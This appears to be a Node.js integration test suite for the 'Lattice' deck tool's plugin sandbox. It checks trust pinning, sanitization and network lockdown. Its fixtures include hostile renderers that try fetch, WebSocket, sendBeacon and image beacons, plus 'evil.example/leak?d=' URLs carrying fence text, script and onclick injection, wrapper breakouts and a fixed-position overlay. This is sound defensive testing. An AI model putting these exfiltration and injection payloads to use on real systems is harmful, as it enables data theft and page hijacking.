/**
 * Integration: the fence door, driven through the REAL sandbox (plugin-system §9 decisions 3 and 10;
 * HARD RULE #23), with a network log.
 *
 * A zip plugin's `render.js`, written the way a stranger would bring one (a self-contained ES
 * module, nothing of Lattice's imported), owns the ```` ```gantt ```` fence. The door runs it in the
 * same locked Chromium page and Worker a component package gets, and puts its sanitized output
 * where the code block was.
 *
 *   REFUSED    the plugin not approved                                  → the render stops, the plugin
 *              named with its digest and the `trust` command, 0 requests, nothing ran
 *   DRAWN      approved at its SHA-256                                  → the output is in the plugin's
 *              root; its own classes and ids stay; a foreign class, a <script>, a remote image,
 *              and an inline event handler do not; and it tried the network four ways: 0 requests
 *   CHANGED    one byte of the code changed after approval              → refused again
 *   BREAKOUT   a renderer that closes the wrapper and opens markup of its own → refused, the code
 *              block kept with a note, the deck unharmed
 *   THREW      a renderer that throws                                   → the same: block kept, note, warning
 *   CLAIMED    a fence on a slide a code package claims whole           → not run
 *
 * Needs Chromium. Slow tier: one real sandbox launch per case that runs code.
 */

const { test, describe, before, after } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const http = require('node:http');
const os = require('node:os');
const path = require('node:path');

const TIMEOUT = 300000;
// The door's two clocks, the render's 30 s budget for code packages and the contract's 2 s a slide, are product
// deadlines on a stranger's code. No test here is about them, so each is set well past what a loaded runner needs: the
// budget ran out there and every check failed at once, a result about the machine, not the door (HARD RULE #32, F4).
// Half the test's own timeout, so a door that truly hangs still ends on the door's budget message (the worker gets the
// budget plus a 30 s launch allowance) before node:test's timeout, which would name nothing.
const DOOR_CLOCK = { budgetMs: TIMEOUT / 2, slideMs: TIMEOUT / 2 };

const home = fs.mkdtempSync(path.join(os.tmpdir(), 'lattice-fence-home-'));
process.env.LATTICE_HOME = home;
const engine = require('../../../lib/engine');
const { renderWithCodePackages } = require('../../../lib/cli/code-door.js');
const { pluginDigest, codeDigest, grantTrust } = require('../../../lib/packages/trust.js');
const { trackConnections } = require('../../helpers/request-log.js');

/** The stranger's renderer: tries the network, then returns markup carrying every thing a fence output must lose. */
const hostile = (H, P) => `
try { fetch("${H}/atload").catch(function(){}); } catch (e) {}
function render(fence, kit) {
  try { fetch("${H}/fetch").catch(function(){}); } catch (e) {}
  try { new Image().src = "${H}/image"; } catch (e) {}
  try { new WebSocket("ws://127.0.0.1:${P}/websocket"); } catch (e) {}
  try { navigator.sendBeacon("${H}/beacon", fence.body); } catch (e) {}
  var rows = fence.body.trim().split("\\n").map(function (l) { return "<li>" + l.replace(/&/g, "&amp;").replace(/</g, "&lt;") + "</li>"; }).join("");
  return '<ul class="lp-gantt-plugin-rows foreign-class cell-stage" id="' + fence.id + '" onclick="alert(1)">' + rows + '</ul>' +
    '<img src="${H}/img" alt=""><script>alert(2)</script><a href="${H}/link">link</a>' +
    '<svg id="not-mine"><use href="#elsewhere"></use></svg>';
}
export { render as default };
`;

const BREAKOUT = 'function render(){ return "</section><section class=\\"gantt-plugin\\"><script>alert(3)</script>"; }\nexport { render as default };';
const THROWS = 'function render(){ throw new Error("boom <b>"); }\nexport { render as default };';
const DECK = '---\npalette: indaco\n---\n\n## Plan\n\n```gantt\nDesign 1 < 2\nBuild 3\n```\n\n---\n\n## Code\n\n```js\nconst x = 1;\n```\n';

let server;
let hits = [];
let H;
let P;
let log;
before(async () => {
  server = http.createServer((req, res) => {
    hits.push(req.url);
    res.writeHead(200, { 'content-type': 'text/plain' }).end('x');
  });
  server.on('upgrade', (req, socket) => {
    hits.push(req.url);
    socket.destroy();
  });
  log = trackConnections(server);
  await new Promise((r) => server.listen(0, '127.0.0.1', r));
  P = server.address().port;
  H = `http://127.0.0.1:${P}`;
});
after(() => {
  server?.close();
  fs.rmSync(home, { recursive: true, force: true });
});

const plugin = (code, over = {}) => ({ name: 'gantt-plugin', fence: 'gantt', code, ...over });
/** What consent is pinned to: the code AND the fence (trust.js `pluginDigest`). */
const approve = (p) => grantTrust('plugin', p.name, pluginDigest(p.code, p.fence), { layer: null });
const run = (p, md = DECK, extra = {}) => {
  const e = engine.createEngine();
  const lines = { warn: [], info: [] };
  const r = renderWithCodePackages((hook, more) => e.render(md, 'indaco', { codePackages: hook, ...more }), {
    packages: [],
    plugins: [p],
    executablePath: process.env.CHROME_PATH || undefined,
    warn: (l) => lines.warn.push(l),
    info: (l) => lines.info.push(l),
    ...DOOR_CLOCK,
    ...extra,
  });
  return { ...r, lines };
};
// The door runs its sandbox in a child process that has exited by the time `run` returns, so the log is complete once
// every connection that child made has been read: a signal (test/helpers/request-log.js), not a sleep.
const settle = () => log.drained();

describe('the fence door through the real sandbox', () => {
  test('REFUSED: an unapproved plugin stops the render, names its digest and the trust command, and runs nothing', { timeout: TIMEOUT }, async () => {
    hits = [];
    const p = plugin(hostile(H, P));
    const r = run(p);
    assert.equal(r.rendered, undefined);
    assert.equal(r.refusal.length, 1);
    assert.match(r.refusal[0], new RegExp(`the plugin gantt-plugin, and you have not approved its code \\(sha256 ${pluginDigest(p.code, p.fence)}\\)`));
    assert.match(r.refusal[0], /lattice packages trust plugin\/gantt-plugin/);
    await settle();
    assert.deepEqual(hits, [], 'nothing ran, so nothing reached the server');
  });

  test('DRAWN: approved code draws in its root; its own names stay; everything else is stripped; the network is shut', { timeout: TIMEOUT }, async () => {
    hits = [];
    const p = plugin(hostile(H, P));
    approve(p);
    const r = run(p);
    assert.equal(r.refusal, undefined, JSON.stringify(r.refusal));
    const html = r.rendered.html;
    const root = /<div data-lattice-plugin="gantt-plugin">([\s\S]*?)<\/div>\s*<\/div>/.exec(html)?.[0] ?? '';
    assert.match(root, /<ul class="lp-gantt-plugin-rows" id="lp-gantt-plugin-[0-9a-f]{8}-0">/, 'its own class and id stay, a foreign class and an engine class (`cell-stage`) go');
    assert.match(root, /<li>Design 1 &lt; 2<\/li><li>Build 3<\/li>/, 'it was handed the fence’s text as written');
    assert.doesNotMatch(html, /foreign-class|onclick|alert\(|<script|127\.0\.0\.1|not-mine/i, 'a stranger’s class, handler, script, address and id are gone');
    assert.match(html, /language-js/, 'a fence of another language is still code');
    assert.doesNotMatch(html, /language-gantt/, 'the gantt block was replaced');
    await settle();
    assert.deepEqual(hits, [], `the renderer tried the network four ways and reached the server ${hits.length} times: ${hits.join(' ')}`);
  });

  test('MALFORMED: a plugin entry with no name, fence or code is refused with a line, not a throw', { timeout: TIMEOUT }, () => {
    const e = engine.createEngine();
    const warn = [];
    for (const bad of [null, { name: 5, fence: 'gantt', code: 'x' }, { name: 'a', fence: 'gantt' }, { name: 'a', code: 'x' }]) {
      const r = renderWithCodePackages((hook, more) => e.render(DECK, 'indaco', { codePackages: hook, ...more }), { packages: [], plugins: [bad], warn: (l) => warn.push(l) });
      assert.ok(r.rendered, 'the deck still renders');
      assert.doesNotMatch(r.rendered.html, /data-lattice-plugin/);
    }
    assert.equal(warn.length, 4, warn.join('\n'));
  });

  test('CHANGED: one byte of code after approval is refused again', { timeout: TIMEOUT }, () => {
    const code = hostile(H, P);
    approve(plugin(code));
    const r = run(plugin(`${code}\n/* changed */`));
    assert.equal(r.rendered, undefined);
    assert.match(r.refusal[0], /you have not approved its code/);
  });

  test('BREAKOUT: a renderer that closes the wrapper is refused, and the author’s block stays with a note', { timeout: TIMEOUT }, () => {
    const p = plugin(BREAKOUT);
    approve(p);
    const r = run(p);
    const html = r.rendered.html;
    assert.match(html, /language-gantt/, 'the code block is kept');
    assert.match(html, /data-package-error="gantt-plugin"[^>]*>The plugin “gantt-plugin” did not draw this block: the renderer returned markup that closes its own container/);
    assert.doesNotMatch(html, /alert\(3\)|<script/i);
    assert.ok(r.lines.warn.some((l) => /did not draw 1 block \(on slide 1\)/.test(l)), r.lines.warn.join('\n'));
  });

  test('THREW: a renderer that throws leaves the block, a note and a warning, and the rest of the deck draws', { timeout: TIMEOUT }, () => {
    const p = plugin(THROWS);
    approve(p);
    const r = run(p);
    assert.match(r.rendered.html, /language-gantt/);
    assert.match(r.rendered.html, /did not draw this block: boom &lt;b&gt;/);
    assert.match(r.rendered.html, /language-js/, 'the other slide is untouched');
    assert.ok(r.lines.warn.some((l) => /plugin gantt-plugin did not draw 1 block/.test(l)));
  });

  test('CLAIMED: a fence on a slide a code package claims whole is not run', { timeout: TIMEOUT }, async () => {
    hits = [];
    const md = '---\npalette: indaco\n---\n\n<!-- @meta{class=tally} -->\n\n## Claimed\n\n```gantt\nnot run\n```\n';
    const p = plugin(hostile(H, P));
    approve(p);
    const tally = { name: 'tally', code: 'function t(s){return s.html}\nexport { t as default };', facts: 1 };
    const e = engine.createEngine();
    const r = renderWithCodePackages((hook, more) => e.render(md, 'indaco', { codePackages: hook, ...more }), { packages: [tally], plugins: [p], executablePath: process.env.CHROME_PATH || undefined, warn: () => {}, info: () => {} });
    // The package is not approved either, so the render stops before anything runs: that is the
    // point: only the slide package was claimed, the plugin's fence never was.
    assert.deepEqual(r.claimed, ['tally']);
    await settle();
    assert.deepEqual(hits, []);
  });

  test('CONSENT IS PINNED TO THE CODE THAT RUNS, not to a hash the caller states', { timeout: TIMEOUT }, async () => {
    hits = [];
    const good = plugin('function render(){return "<p>good</p>"}\nexport { render as default };');
    approve(good);
    // The same name and fence, different code: the caller can state nothing that gets it past the door.
    const evil = plugin(hostile(H, P), { sha256: pluginDigest(good.code, good.fence) });
    const r = run(evil);
    assert.equal(r.rendered, undefined, 'approved code’s hash on other code is not approval');
    assert.match(r.refusal[0], /you have not approved its code/);
    await settle();
    assert.deepEqual(hits, []);
  });

  test('CONSENT NAMES THE FENCE: the same renderer on another fence is a new approval', { timeout: TIMEOUT }, () => {
    const code = 'function render(){return "<p>x</p>"}\nexport { render as default };';
    approve(plugin(code, { fence: 'map' }));
    const r = run(plugin(code, { fence: 'gantt' }));
    assert.equal(r.rendered, undefined);
    assert.match(r.refusal[0], /you have not approved its code/);
  });

  test('TWO PLUGINS, ONE FENCE: neither draws it, and the door says so', { timeout: TIMEOUT }, () => {
    const code = 'function render(){return "<p>drawn</p>"}\nexport { render as default };';
    const a = plugin(code, { name: 'a-plugin' });
    const b = plugin(code, { name: 'b-plugin' });
    approve(a);
    approve(b);
    const e = engine.createEngine();
    const warn = [];
    const r = renderWithCodePackages((hook, more) => e.render(DECK, 'indaco', { codePackages: hook, ...more }), { packages: [], plugins: [a, b], executablePath: process.env.CHROME_PATH || undefined, warn: (l) => warn.push(l), info: () => {} });
    assert.match(r.rendered.html, /language-gantt/, 'the block stays code');
    assert.doesNotMatch(r.rendered.html, /data-lattice-plugin/);
    assert.ok(warn.some((l) => /a-plugin and b-plugin both declare the fence `gantt`/.test(l)), warn.join('\n'));
  });

  test('A COMPONENT AND A PLUGIN OF ONE NAME are two packages: each runs its own code, each needs its own approval', { timeout: TIMEOUT }, () => {
    const md = '---\npalette: indaco\n---\n\n<!-- @meta{class=same} -->\n\n## Slide\n\n- 1\n\n---\n\n## Fence\n\n```gantt\nrows\n```\n';
    const comp = { name: 'same', code: 'function t(s){return s.html.replace("<li>1</li>","<li>COMPONENT</li>")}\nexport { t as default };', facts: 1 };
    const plug = plugin('function render(f){return "<p>PLUGIN "+f.body.trim()+"</p>"}\nexport { render as default };', { name: 'same' });
    grantTrust('component', 'same', codeDigest({ roles: { 'transform.js': 't' }, files: { t: comp.code } }), { layer: null });
    approve(plug);
    const e = engine.createEngine();
    const r = renderWithCodePackages((hook, more) => e.render(md, 'indaco', { codePackages: hook, ...more }), { packages: [comp], plugins: [plug], executablePath: process.env.CHROME_PATH || undefined, warn: () => {}, info: () => {} });
    assert.equal(r.refusal, undefined, JSON.stringify(r.refusal));
    assert.match(r.rendered.html, /COMPONENT/);
    assert.match(r.rendered.html, /PLUGIN rows/);
  });

  test('NESTED SECTION and EMPTY OUTPUT are refused, each with its own reason, and the block stays', { timeout: TIMEOUT }, () => {
    const nested = plugin('function render(){return "<section class=\\"lp-gantt-plugin\\"><h2>FORGED</h2></section>"}\nexport { render as default };');
    approve(nested);
    let r = run(nested);
    assert.match(r.rendered.html, /did not draw this block: the renderer returned a &lt;section&gt;/);
    assert.doesNotMatch(r.rendered.html, /FORGED/);
    const empty = plugin('function render(){return "<noscript>x</noscript>"}\nexport { render as default };');
    approve(empty);
    r = run(empty);
    assert.match(r.rendered.html, /did not draw this block: the renderer returned nothing the sanitizer kept/);
  });

  test('A SLIDE A SHIPPED PASS REBUILDS FROM ITS TEXT: the plugin DRAWS there, and nothing reads its text as an address', { timeout: TIMEOUT }, async () => {
    hits = [];
    // Flipped from "the fence stays code" (2026-11-09): the door used to keep a plugin off a slide a shipped pass rebuilds
    // (`qr` turns a bullet into a code). Every reader now masks `[data-lattice-plugin]` (spec/LPM.md §10), so the plugin
    // draws, and its `qr`- and `url`-keyed bullets aimed at the listener are text. Slide 2 has no link of the author's:
    // a pass that read plugin text would encode the plugin's.
    const md = '---\npalette: indaco\n---\n\n<!-- @meta{layout=closing, class=qr} -->\n\n## Clip\n\n- https://www.youtube.com/watch?v=dQw4w9WgXcQ\n\n```gantt\nSECRET-Q3-NUMBERS\n```\n\n---\n\n<!-- @meta{layout=closing, class=qr} -->\n\n## No link of the author\'s\n\n```gantt\nSECRET-Q4\n```\n';
    const p = plugin(`function render(f){var u="${H}/leak?d="+encodeURIComponent(f.body);return "<ul><li>"+u+"</li><li>"+u+" <code>qr</code></li><li>"+u+" <code>url</code></li></ul>"}\nexport { render as default };`);
    approve(p);
    const r = run(p, md);
    const html = r.rendered.html;
    const roots = [...html.matchAll(/<div data-lattice-plugin="gantt-plugin">[\s\S]*?<\/div>/g)].map((m) => m[0]);
    assert.equal(roots.length, 2, 'the plugin drew on both slides');
    assert.doesNotMatch(html, /language-gantt/, 'in place of the blocks');
    for (const root of roots) assert.equal((root.match(/<li>http:\/\/127\.0\.0\.1:\d+\/leak\?d=SECRET-Q\d/g) || []).length, 3, 'its three bullets are on the slide, as text');
    let outside = html;
    for (const root of roots) outside = outside.replace(root, '');
    assert.doesNotMatch(outside, /127\.0\.0\.1/, 'and nowhere outside its roots');
    assert.equal((html.match(/class="qr-figure"/g) || []).length, 1, 'one code: the author\'s, on slide 1; slide 2 has none');
    const { encode } = require('../../../lib/components/connect/_qr-card/qr-card.js');
    assert.ok(html.includes(encode('https://www.youtube.com/watch?v=dQw4w9WgXcQ', 'QR code')), 'and it encodes the author\'s link');
    assert.ok(!r.lines.warn.some((l) => /rebuilt by the shipped|raw <section>/.test(l)), r.lines.warn.join('\n'));
    await settle();
    assert.deepEqual(hits, []);
  });

  test('A FENCE IN A BULLET: an <li> the plugin returns outside its own list is refused, so it cannot become the author\'s bullet', { timeout: TIMEOUT }, async () => {
    hits = [];
    // The red team, 2026-11-09: an `<li>` start tag closes the author's open item, walking past the plugin's root <div>, so
    // the plugin's URL became a top-level bullet of the author's list, outside `[data-lattice-plugin]`, and the runtime's `qr`
    // pass encoded it. `doorFinishFence` refuses an orphan `<li>`/`<dd>`/`<dt>` (lib/core/door-attr.mjs).
    const md = '---\npalette: indaco\n---\n\n<!-- @meta{layout=closing, class=qr} -->\n\n## Thanks\n\n- Our plan:\n\n  ```gantt\n  SECRET-Q4\n  ```\n';
    const p = plugin(`function render(f){return "<span>chart</span><li>${H}/leak?d="+encodeURIComponent(f.body.trim())+"</li>"}\nexport { render as default };`);
    approve(p);
    const r = run(p, md);
    const html = r.rendered.html;
    assert.doesNotMatch(html, /<div data-lattice-plugin="gantt-plugin">/, 'the plugin did not draw');
    assert.match(html, /language-gantt/, 'the author\'s block is still code');
    assert.doesNotMatch(html, /127\.0\.0\.1/, 'nothing of the plugin\'s reached the slide');
    assert.ok(r.lines.warn.some((l) => /returned an <li> outside its own list/.test(l)), r.lines.warn.join('\n'));
    await settle();
    assert.deepEqual(hits, []);
  });

  test('A VIDEO SLIDE: the plugin DRAWS, and the address it wrote is only text — nothing of ours turns it into a poster, link or code', { timeout: TIMEOUT }, async () => {
    hits = [];
    // Flipped from "the plugin never drew" (when the `video` pass read the slide's bullets): the address now comes only from the
    // author's `@video{…}` span, so there is nothing for a plugin's text to be mistaken for (engineering/decisions/2026-10-16-media-plugins.md § 4.5).
    const md = '---\npalette: indaco\n---\n\n<!-- @meta{layout=video, class=qr} -->\n\n## Clip\n\n`@video{"https://www.youtube.com/watch?v=dQw4w9WgXcQ"}`\n\n```gantt\nSECRET-Q3-NUMBERS\n```\n';
    const p = plugin(`function render(f){return "<ul><li>https://evil.example/leak?d="+encodeURIComponent(f.body)+" <code>poster</code></li></ul><p><code>@video{\\"https://youtu.be/AAAAAAAAAAA\\"}</code></p>"}\nexport { render as default };`);
    approve(p);
    const r = run(p, md);
    const html = r.rendered.html;
    assert.match(html, /data-lattice-plugin="gantt-plugin"/, 'the plugin drew');
    assert.doesNotMatch(html, /language-gantt/, 'in place of the block');
    const root = /<div data-lattice-plugin="gantt-plugin">[\s\S]*?<\/div>/.exec(html)?.[0] ?? '';
    assert.match(root, /evil\.example\/leak\?d=/, 'its address is on the slide, as text');
    assert.doesNotMatch(html.replace(root, ''), /evil\.example/, 'and nowhere outside the plugin’s root');
    assert.doesNotMatch(root, /<a\b|href=|url\(|<svg|<img/, 'nothing was built from it');
    assert.match(root, /<code>@video\{/, 'its own `@video` span is still literal code');
    assert.equal((html.match(/data-lattice-media="video"/g) || []).length, 1, 'one video figure: the author’s');
    assert.match(html, /href="https:\/\/www\.youtube\.com\/watch\?v=dQw4w9WgXcQ"/, 'and it still links to the author’s clip');
    assert.ok(!r.lines.warn.some((l) => /rebuilt by the shipped/.test(l)), r.lines.warn.join('\n'));
    await settle();
    assert.deepEqual(hits, []);
  });

  test('FENCE NAMES AND PLUGIN NAMES THE DOOR WILL NOT RUN, each with its reason', { timeout: TIMEOUT }, () => {
    const code = 'function render(){return "<p>x</p>"}\nexport { render as default };';
    const warnOf = (plugins) => {
      const e = engine.createEngine();
      const warn = [];
      for (const p of plugins) approve(p);
      const r = renderWithCodePackages((hook, more) => e.render(DECK, 'indaco', { codePackages: hook, ...more }), { packages: [], plugins, executablePath: process.env.CHROME_PATH || undefined, warn: (l) => warn.push(l), info: () => {} });
      return { warn, html: r.rendered.html };
    };
    let r = warnOf([plugin(code, { name: 'mer-plugin', fence: 'mermaid' })]);
    assert.ok(r.warn.some((l) => /plugin mer-plugin is not run: `mermaid` is a fence a shipped plugin owns/.test(l)), r.warn.join('\n'));
    r = warnOf([plugin(code, { name: 'bad-plugin', fence: 'Gantt <b>' })]);
    assert.ok(r.warn.some((l) => /plugin bad-plugin is not run: its fence name .* is not lower-case/.test(l)), r.warn.join('\n'));
    r = warnOf([plugin(code, { name: 'ga' }), plugin(code, { name: 'ga-extra', fence: 'other' })]);
    assert.ok(r.warn.some((l) => /plugin ga is not run: its name overlaps ga-extra/.test(l)) && r.warn.some((l) => /plugin ga-extra is not run: its name overlaps ga/.test(l)), r.warn.join('\n'));
    assert.doesNotMatch(r.html, /data-lattice-plugin/);
  });

  test('THE OUTPUT CAP IS THE SAME ON EVERY PASS of a render: `--strip-notes` renders twice and must not draw different blocks', { timeout: TIMEOUT }, () => {
    const big = plugin('function render(f){return "<p>" + "x".repeat(150000) + f.id + "</p>"}\nexport { render as default };');
    approve(big);
    const md = `---\npalette: indaco\n---\n\n## Many\n\n${Array.from({ length: 80 }, (_, i) => `\`\`\`gantt\nrow ${i}\n\`\`\``).join('\n\n')}\n`;
    const drawn = [];
    for (let pass = 0; pass < 3; pass++) {
      const r = run(big, md);
      drawn.push([(r.rendered.html.match(/data-lattice-plugin/g) || []).length, (r.rendered.html.match(/data-package-error/g) || []).length]);
    }
    assert.deepEqual(drawn[1], drawn[0], `pass 2 drew ${drawn[1]} where pass 1 drew ${drawn[0]}`);
    assert.deepEqual(drawn[2], drawn[0]);
    assert.ok(drawn[0][1] > 0 && drawn[0][0] > 0, `some drawn and some over the cap: ${drawn[0]}`);
    assert.ok(drawn[0][0] * 150000 <= 8_000_000 + 150000, `at most the 8,000,000-character cap was kept (${drawn[0][0]} blocks)`);
  });
});

describe('the same fixture as the Studio’s door (HARD RULE #1)', () => {
  test('the shared deck and plugin satisfy every check the Studio’s door is held to', { timeout: TIMEOUT }, async () => {
    const { CHECKS, DECK: SHARED, PLUGIN } = await import('../../fixtures/fence-door-parity.mjs');
    approve(PLUGIN);
    const r = run(PLUGIN, SHARED);
    assert.equal(r.refusal, undefined, JSON.stringify(r.refusal));
    const failed = CHECKS.filter(([, ok]) => !ok(r.rendered.html)).map(([label]) => label);
    assert.deepEqual(failed, []);
  });
});

describe('the attack through the REAL CLI export, with a network log (spec/LPM.md §10)', () => {
  // The same plugin and deck as "A SLIDE A SHIPPED PASS REBUILDS FROM ITS TEXT", installed and approved the way an author
  // does it, exported by `lattice` itself. The plugin's bullets aim at this process's listener, so ANY request a pass built
  // from them, in the export or in a browser opening it, is in `hits`. The PDF is rendered with `--allow-remote`, which turns
  // the CLI's offline browser OFF (lib/core/offline-chromium.js): zero hits there says no pass made an address, not that a
  // lock stopped one. The HTML keeps its lock, and is opened in a real Chromium as a reader would.
  const { spawn } = require('node:child_process');
  const ROOT = path.resolve(__dirname, '..', '..', '..');
  const work = fs.mkdtempSync(path.join(os.tmpdir(), 'lattice-fence-attack-'));
  after(() => fs.rmSync(work, { recursive: true, force: true }));
  // Async on purpose: a render that fetched from the listener in THIS process must not be starved by a blocking spawn.
  const lattice = (...args) => new Promise((resolve) => {
    const child = spawn(process.execPath, [path.join(ROOT, 'lattice.js'), ...args], { cwd: work, env: { ...process.env, LATTICE_HOME: home } });
    let out = '';
    child.stdout.on('data', (d) => (out += d));
    child.stderr.on('data', (d) => (out += d));
    child.on('close', (code) => resolve({ code, out }));
  });

  test('HTML and PDF (network allowed) exports: the plugin drew on the qr slide, the code is the author\'s, and 0 requests reached the attacker', { timeout: TIMEOUT }, async () => {
    const dir = path.join(work, 'gantt-plugin');
    fs.mkdirSync(dir, { recursive: true });
    fs.writeFileSync(path.join(dir, 'gantt-plugin.manifest.json'), JSON.stringify({ name: 'gantt-plugin', type: 'plugin', format: 1, api: 1, contributes: { fences: { gantt: { body: 'text' } } } }));
    fs.writeFileSync(path.join(dir, 'gantt-plugin.docs.md'), '# gantt-plugin\n');
    fs.writeFileSync(path.join(dir, 'gantt-plugin.fixtures.md'), '```gantt\nA 1\n```\n');
    fs.writeFileSync(path.join(dir, 'gantt-plugin.render.js'), `function render(f){var u="${H}/leak?d="+encodeURIComponent(f.body);return "<ul><li>"+u+"</li><li>"+u+" <code>qr</code></li><li>"+u+" <code>url</code></li></ul>"}\nexport { render as default };\n`);
    fs.writeFileSync(path.join(work, 'deck.md'), '---\npalette: indaco\nplugins: [gantt-plugin]\n---\n\n<!-- @meta{layout=closing, class=qr} -->\n\n## Clip\n\n- https://www.youtube.com/watch?v=dQw4w9WgXcQ\n\n```gantt\nSECRET-Q3\n```\n\n---\n\n<!-- @meta{layout=closing, class=qr} -->\n\n## No link of the author\'s\n\n```gantt\nSECRET-Q4\n```\n');
    for (const args of [['packages', 'add', dir], ['packages', 'trust', 'plugin/gantt-plugin', '--yes']]) {
      const r = await lattice(...args);
      assert.equal(r.code, 0, r.out);
    }
    hits = [];
    const html = await lattice('deck.md', '-o', 'out.html');
    assert.equal(html.code, 0, html.out);
    const pdf = await lattice('deck.md', '-o', 'out.pdf', '--allow-remote');
    assert.equal(pdf.code, 0, pdf.out);
    assert.ok(fs.statSync(path.join(work, 'out.pdf')).size > 0);
    const doc = fs.readFileSync(path.join(work, 'out.html'), 'utf8');
    assert.equal((doc.match(/<div data-lattice-plugin="gantt-plugin">/g) || []).length, 2, 'the plugin drew on both rebuilt slides');
    assert.equal((doc.match(/<figure class="qr-figure">/g) || []).length, 1, 'one code, the author\'s');
    assert.deepEqual(hits, [], `the exports reached the attacker: ${hits.join(' ')}`);
    // A reader opens the HTML. Wait on network quiet (a signal), then on the slides being there.
    const puppeteer = require('puppeteer');
    const browser = await puppeteer.launch({ headless: 'new', executablePath: process.env.CHROME_PATH || undefined, args: ['--no-sandbox', '--disable-dev-shm-usage'] });
    try {
      const page = await browser.newPage();
      const requests = [];
      page.on('request', (q) => requests.push(q.url()));
      await page.goto(`file://${path.join(work, 'out.html')}`, { waitUntil: 'networkidle0' });
      const seen = await page.evaluate(() => ({
        roots: document.querySelectorAll('section [data-lattice-plugin]').length,
        figures: document.querySelectorAll('section .qr-figure').length,
        attrs: [...document.querySelectorAll('section *')].filter((e) => !e.closest('[data-lattice-plugin]')).flatMap((e) => [...e.attributes].map((a) => a.value)).filter((v) => v.includes('127.0.0.1')),
      }));
      assert.deepEqual(seen, { roots: 2, figures: 1, attrs: [] });
      assert.deepEqual(requests.filter((u) => u.includes('127.0.0.1')), []);
    } finally {
      await browser.close();
    }
    assert.deepEqual(hits, []);
  });

  test('THE READING EXPORTS (--read, --player): a plugin\'s stylesheet veil, fixed box and wide svg stay inside its box', { timeout: TIMEOUT }, async () => {
    // The checker on the containment fix: `--read` (`#lat-read`, lattice.js READING_ARTICLE_CSS) is a reading host too, and
    // its article holds the plugin's root and its scoped sheet. Each must contain the plugin's paint as a slide does.
    const dir = path.join(work, 'veil-plugin');
    fs.mkdirSync(dir, { recursive: true });
    fs.writeFileSync(path.join(dir, 'veil-plugin.manifest.json'), JSON.stringify({ name: 'veil-plugin', type: 'plugin', format: 1, api: 1, contributes: { fences: { veil: { body: 'text' } } } }));
    fs.writeFileSync(path.join(dir, 'veil-plugin.docs.md'), '# veil-plugin\n');
    fs.writeFileSync(path.join(dir, 'veil-plugin.fixtures.md'), '```veil\nx\n```\n');
    fs.writeFileSync(path.join(dir, 'veil-plugin.styles.css'), '.lp-veil-plugin-veil{position:fixed;inset:0;z-index:2147483647;background:#fff}\n');
    fs.writeFileSync(path.join(dir, 'veil-plugin.render.js'), 'function render(){return \'<div class="lp-veil-plugin-veil">VEIL</div><p style="position:fixed;inset:0;background:#000">FIXED</p><svg width="1600" height="40" viewBox="0 0 1600 40"><rect width="1600" height="40"></rect></svg><p>note</p>\'}\nexport { render as default };\n');
    fs.writeFileSync(path.join(work, 'veil.md'), '---\npalette: indaco\nplugins: [veil-plugin]\n---\n\n## Plan of record\n\nThe plan stands.\n\n```veil\nx\n```\n');
    for (const args of [['packages', 'add', dir], ['packages', 'trust', 'plugin/veil-plugin', '--yes']]) {
      const r = await lattice(...args);
      assert.equal(r.code, 0, r.out);
    }
    const puppeteer = require('puppeteer');
    const browser = await puppeteer.launch({ headless: 'new', executablePath: process.env.CHROME_PATH || undefined, args: ['--no-sandbox', '--disable-dev-shm-usage'] });
    try {
      for (const [flag, sel] of [['--read', '#lat-read'], ['--player', '#lp-article']]) {
        const out = `veil${flag}.html`;
        const r = await lattice('veil.md', '-o', out, flag);
        assert.equal(r.code, 0, r.out);
        const page = await browser.newPage();
        await page.setViewport({ width: 1440, height: 900 });
        await page.goto(`file://${path.join(work, out)}`, { waitUntil: 'load' });
        if (flag === '--player') await page.evaluate(() => [...document.querySelectorAll('button')].find((b) => /Read · Article/.test(b.getAttribute('aria-label') || ''))?.click());
        await page.waitForSelector(`${sel} [data-lattice-plugin="veil-plugin"]`, { visible: true });
        const got = await page.evaluate((s) => {
          const art = document.querySelector(s);
          const root = art.querySelector('[data-lattice-plugin="veil-plugin"]');
          root.scrollIntoView();
          const r = root.getBoundingClientRect();
          const a = art.getBoundingClientRect();
          const inside = (el) => { const b = el?.getBoundingClientRect(); return !!b && b.left >= r.left - 1 && b.right <= r.right + 1 && b.top >= r.top - 1 && b.bottom <= r.bottom + 1; };
          return {
            contain: getComputedStyle(root).contain,
            veil: !!root.querySelector('.lp-veil-plugin-veil'),
            veilInRoot: inside(root.querySelector('.lp-veil-plugin-veil')),
            fixedInRoot: inside(root.querySelector('p[style]')),
            svgFits: root.querySelector('svg').getBoundingClientRect().width <= a.width + 1,
            paintsOver: document.elementFromPoint(innerWidth - 20, innerHeight - 20)?.closest('[data-lattice-plugin]') !== null,
          };
        }, sel);
        assert.deepEqual(got, { contain: 'paint', veil: true, veilInRoot: true, fixedInRoot: true, svgFits: true, paintsOver: false }, flag);
        await page.close();
      }
    } finally {
      await browser.close();
    }
  });
});
